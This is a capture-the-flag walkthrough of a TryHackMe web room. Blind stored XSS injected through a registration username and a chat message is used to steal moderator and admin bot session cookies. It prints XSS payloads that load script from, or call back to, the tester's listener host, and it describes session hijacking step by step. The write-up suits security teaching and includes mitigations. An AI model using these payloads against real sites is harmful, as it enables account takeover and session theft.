
# TryHackMe — What's Your Name? | Walkthrough


> **Platform:** TryHackMe  

> **Room:** What's Your Name?  

> **Category:** Web Application Security  

> **Techniques:** Virtual-host enumeration, blind stored cross-site scripting (XSS), session hijacking, authenticated chat testing  

> **Tools:** Kali Linux, OpenVPN, Firefox Developer Tools, Burp Suite, Python HTTP server

> [!NOTE]

> This walkthrough documents testing performed in an authorized TryHackMe lab. Session identifiers, flags, and any other sensitive values are redacted. Screenshots are placeholders to replace with your own captures.

## Overview

The room involved two related objectives: gaining access to a **moderator account**, followed by accessing an **administrator panel**. Both stages hinged on stored XSS, but each had a different injection surface and automated review flow.

The first stage exploited the registration workflow on `worldwap.thm`. A moderator review process rendered the attacker-controlled **username** as HTML, allowing JavaScript to execute in another browser. The second stage involved an authenticated chat application at `login.worldwap.thm`, where messages were inserted into the DOM as HTML and processed by an Admin Bot. Resetting/moving the bot to the chat page proved important for reaching the administrator's authenticated context.

## Lab setup

The target machine was accessed over the TryHackMe VPN. The room used hostname-based routing, so the target IP was mapped to both hostnames in `/etc/hosts`:

```text

<TARGET_IP> worldwap.thm login.worldwap.thm

```

Both names could resolve to the same IP and port while serving different sites, because the web server selected the virtual host based on the HTTP `Host` header.


![](screenshots/Pasted%20image%2020261023220654.png)

## Part 1 — Accessing the moderator account

### 1. Discovering the registration and login workflows

The registration page was available at:

```text

http://worldwap.thm/public/html/register.php

```

It accepted `username`, `password`, `email`, and `name`, and explained that newly registered accounts would be reviewed by a site moderator. The login page also instructed users to visit `login.worldwap.thm` after registration. This suggested that a privileged reviewer would eventually process user-submitted registration data.
![](screenshots/Pasted%20image%2020261023220912.png)

After we register a user and try to login, it says **user not verified.**
![](screenshots/Pasted%20image%2020261023221303.png)

Th `login.php` page also instructs us to visit `login.worldap.thm` to login.
When this page was visited it was empty.
![](screenshots/Pasted%20image%2020261023221014.png)

The source-code comment on the `login.worldap.thm` host mentioned that `login.php` should be updated for proper redirection. It was a clue about the application's workflow, not itself evidence of a vulnerability.
![](screenshots/Pasted%20image%2020261023221048.png)

The login given by
![](screenshots/Pasted%20image%2020261023221809.png)


### 2. Examining the registration JavaScript and API

The frontend loaded `register.js`, which gathered the form values and submitted JSON to the backend:

```javascript

fetch('../../api/register.php', {

  method: 'POST',

  headers: {

    'Content-Type': 'application/json',

    'X-THM-API-Key': '<REDACTED_API_KEY>'

  },

  body: JSON.stringify({ username, password, email, name })

});

```

The API key was exposed to browser-side code. That alone did not establish a separate authentication bypass; it meant the value should not be treated as a secret. More importantly, the server's handling and later rendering of submitted fields needed testing.

A normal registration request looked like:

```http

POST /api/register.php HTTP/1.1

Host: worldwap.thm

Content-Type: application/json

X-THM-API-Key: <REDACTED_API_KEY>

  

{"username":"testuser","password":"<TEST_PASSWORD>","email":"test@example.com","name":"Test"}

```

The response indicated successful registration, but the account could not yet log in because it had not been verified by the moderator.

![](screenshots/Pasted%20image%2020261023222048.png)

 Burp Repeater request and successful response.
![](screenshots/Pasted%20image%2020261023222117.png)

### 3. Identifying the injection point

I tested registration fields using Burp Repeater. Early attempts containing unescaped double quotes caused an unexpected database error:

```text

Registration failed: Column 'username' cannot be null

```

The problem was malformed JSON rather than a proven XSS defense. When manually editing a JSON request, double quotes within a string must be escaped (`\"`), or HTML attributes can use single quotes.

A subsequent error revealed that the `username` database column also had a length limit:

```text

Registration failed: Data too long for column 'username' at row 1

```

Testing showed that the **username** field was the relevant injection point, rather than the `name` field. A short HTML image element was used as an initial out-of-band probe:


```json

{

  "username": "<img src='http://<KALI_TUN_IP>:8000/xss-test'>",

  "password": "<TEST_PASSWORD>",

  "email": "test@example.com",

  "name": "Test"

}

```

A Python HTTP server on Kali logged a request to `/xss-test` from a remote lab address. This confirmed that the injected HTML caused an external resource request. **An image request alone did not prove JavaScript execution.**

```bash

python3 -m http.server 8000

```

  

Malformed JSON/database error.  
![](screenshots/Pasted%20image%2020261023223617.png)

Username length restriction.  
![](screenshots/Pasted%20image%2020261023223118.png)

`/xss-test` callback in the Kali listener.
![](screenshots/Pasted%20image%2020261023222551.png)

### 4. Confirming blind stored XSS

To distinguish HTML injection from actual JavaScript execution, I tested a JavaScript-driven callback. The request reached the Kali listener as `/j`, establishing that JavaScript executed in the reviewing browser.

A short external-script reference also helped work around the limited username length:

```html

<script src=//<KALI_TUN_IP>:8000/x.js></script>

```

The referenced file could be served by the same Python HTTP server. The `//` URL syntax inherits the page's scheme; in this HTTP-based lab, it loaded the script over HTTP. Hosting JavaScript externally meant the registration field needed to contain only a short loader, while the test logic resided in `x.js`.

The x.js contains following payload.
![](screenshots/Pasted%20image%2020261023223838.png)

The evidence therefore progressed from **HTML resource loading** to **remote JavaScript execution**, consistent with blind stored XSS during moderator review.


JavaScript-triggered `/x.js` callback.  

![](screenshots/Pasted%20image%2020261023224115.png)

![](screenshots/Pasted%20image%2020261023224155.png)

### 5. Understanding the moderator session and obtaining Flag 1

Firefox Developer Tools showed that a `PHPSESSID` cookie on the login host was scoped to `.worldwap.thm`, with `Path=/` and `HttpOnly=false`. This configuration made the session cookie readable through JavaScript in my own browser and eligible for both subdomains, subject to normal browser cookie rules.

In the authorized lab, the XSS chain exposed a moderator session identifier. Replacing the local browser's session cookie with that authenticated session caused the application to recognize the browser as the moderator, without a password-based login. The moderator account then revealed the first flag.

> **Important:** Assigning `document.cookie = 'PHPSESSID=…'` **sets** a cookie in the current browser. It does not retrieve a cookie. The session value had been obtained earlier in the lab workflow.

**Screenshot placeholder:** `screenshots/11-cookie-attributes.png` — Cookie attributes with values redacted.  

![](screenshots/Pasted%20image%2020261023224318.png)

Make sure to open two python servers one for serving file and other for sending session back to attacker.

Server 1 with successful serve of` x.js`:
![](screenshots/Pasted%20image%2020261023225501.png)

After successful execution of the script on the moderator's browser I got his session.
![](screenshots/Pasted%20image%2020261023225601.png)

Now I pasted the session in the local storage (firefox browser developer tool -> Storage -> Cookies) and got Flag 1 (after refreshing it).
![](screenshots/Pasted%20image%2020261023225847.png)

![](screenshots/Pasted%20image%2020261023225936.png)

## Part 2 — Accessing the administrator panel

### 6. Exploring the moderator chat application

After entering the moderator account, I found a chat application at:

```text

http://login.worldwap.thm/chat.php

```

The interface included an **Admin Bot**, a message composer, a **Reset/Move Admin Bot to chat.php page** button, and a **Clear all chats** button.
![](screenshots/Pasted%20image%2020261023230851.png)

Normal chat messages were submitted through a form-encoded request:

```http

POST /chat.php HTTP/1.1

Host: login.worldwap.thm

Content-Type: application/x-www-form-urlencoded

  

message=Hello

```

![](screenshots/Pasted%20image%2020261023230951.png)

The page also made repeated requests to `fetch_messages.php` with a `lastMessageTime` parameter. This was consistent with ordinary HTTP polling for new messages, **not by itself a vulnerability**.

The reset button sent a request to `/block.php` and returned `Reset completed`. The clear button was wired to `/clear.php`. Both were state-changing operations exposed through GET requests; they were potential CSRF review points, but CSRF was **not demonstrated** during this room.

![](screenshots/Pasted%20image%2020261023231052.png)
### 7. Confirming HTML injection and JavaScript execution in chat

I first sent a harmless formatting probe:

```html

<b>THM-Test</b>

```

![](screenshots/Pasted%20image%2020261023231221.png)

Firefox's DOM inspector showed that the message contained a real `<b>` element rather than escaped text. This confirmed that message content was interpreted as HTML.

![](screenshots/Pasted%20image%2020261023231246.png)

I then used a minimal JavaScript proof of concept:

```html

<svg onload=alert(1)>

```

The browser displayed the alert, confirming JavaScript execution in my own chat session. To establish whether the Admin Bot also processed the content, I used a callback-based test and observed `/admin-test` requests from both my own machine and a different lab IP. This strongly supported execution in the bot's browser.
![](screenshots/Pasted%20image%2020261023231413.png)
### 8. Recovering from a redirecting XSS payload

One test used JavaScript navigation to send a callback. Because the chat message remained present, reopening `chat.php` caused my own browser to navigate to the Kali listener again, where Python returned `404 File not found`. The `404` meant only that the callback path was not a file on the listener; the HTTP request itself had succeeded.

To recover, I temporarily disabled JavaScript in Firefox, inspected the **Clear all chats** button, and found its event listener:


```javascript

document.getElementById('clearChat').addEventListener('click', function () {

  var xhr = new XMLHttpRequest();

  xhr.open('GET', 'clear.php', true);

  // On success, the page reloads.

  xhr.send();

});

```

I issued the corresponding authenticated request in Burp Repeater. It returned `200 OK` with `done`, and the stored messages were cleared. A manually typed request initially produced `408 Request Timeout` because its headers were not properly terminated; adding the required blank line after the headers fixed the request framing.

This experience showed why a **non-navigating callback** is usually easier to work with during blind-XSS testing.
### 9. Understanding the Admin Bot reset and obtaining Flag 2

The chat-based stored XSS exposed the administrator's session cookie. To trigger the Admin Bot, I clicked the **Reset/Move Admin Bot to chat.php page** button, which caused the bot to revisit the vulnerable chat page and execute the injected JavaScript. This allowed me to capture the administrator's valid session identifier and use it to access the **admin panel**, where I retrieved the second flag.

Payload used in the chat.
![](screenshots/Pasted%20image%2020261023231839.png)
Send the payload in the message.

Press the reset button to reset the bot and make your script get executed on his side.  
![](screenshots/Pasted%20image%2020261023232447.png)

You get the admin session at your listener.
![](screenshots/Pasted%20image%2020261023232327.png)

## Findings Summary

| Finding | Evidence | Status |
|---|---|---|
| Registration-stage blind stored XSS | Username injection; remote JavaScript callback | Confirmed |
| Chat-stage stored XSS | HTML parsed into DOM; alert; remote callback | Confirmed / strong remote-bot evidence |
| JavaScript-readable PHP session cookie | `HttpOnly=false`; observed cookie accessibility | Confirmed in tested contexts |
| Session-based account impersonation | Moderator and administrator access in the lab | Confirmed |
| Polling endpoint weakness | Repeated `fetch_messages.php` requests | Not demonstrated |
| CSRF on reset/clear endpoints | State-changing GET requests | Potential; not demonstrated |

## Root causes and mitigations

1. **Unsafe rendering of untrusted content.** Encode untrusted values according to their output context; render plain-text fields with `textContent` rather than `innerHTML`; use a proven HTML sanitizer only where rich text is genuinely required.
2. **Missing defense in depth for browser-executable content.** Apply a restrictive Content Security Policy (CSP) to reduce the impact of inline event handlers and unauthorized script sources. CSP supplements, rather than replaces, correct output encoding.
3. **Exposed session cookies.** Mark authentication cookies `HttpOnly` and `Secure` where HTTPS is used, configure an appropriate `SameSite` policy, and regenerate session identifiers after authentication or privilege changes.
4. **Insufficient separation of privileged bot contexts.** Minimize the permissions of automated reviewers, isolate their browser profiles, and avoid exposing privileged sessions to untrusted content.
5. **State-changing GET requests.** Use appropriate HTTP methods and validate anti-CSRF protections for operations such as resetting bots and clearing chats.
6. **Verbose database errors.** Return generic client-facing validation errors while recording diagnostic details securely on the server.

## Lessons learned

- Virtual hosts can serve different applications on the **same IP and port**.
- A successful registration response does not establish that submitted content is safe when later displayed.
- A callback from an HTML `<img>` demonstrates resource loading; a JavaScript-triggered callback is stronger XSS evidence.
- When editing JSON manually in Burp, escaping and correct request framing matter.
- An externally hosted JavaScript file can make a short injection point sufficient for a larger test.
- `HttpOnly=false` makes session cookies accessible to JavaScript, increasing the impact of XSS.
- A bot's display name does not guarantee its authenticated role; verify actual account privileges.
- Redirecting XSS payloads can disrupt the testing browser and require cleanup.
- Observed results should be distinguished from assumptions about unseen backend behavior.

## Conclusion

This room demonstrated a two-stage web-application compromise in an authorized lab: **registration-based blind stored XSS enabled moderator access**, and **chat-based stored XSS, combined with the Admin Bot reset workflow, enabled administrator access**. The central lesson is that untrusted content executed in a privileged browser can turn a rendering flaw into a session-security failure. Robust output encoding, safer session-cookie settings, and privilege isolation would substantially reduce this risk.

---
*Write-up By: Mohib Ilyass*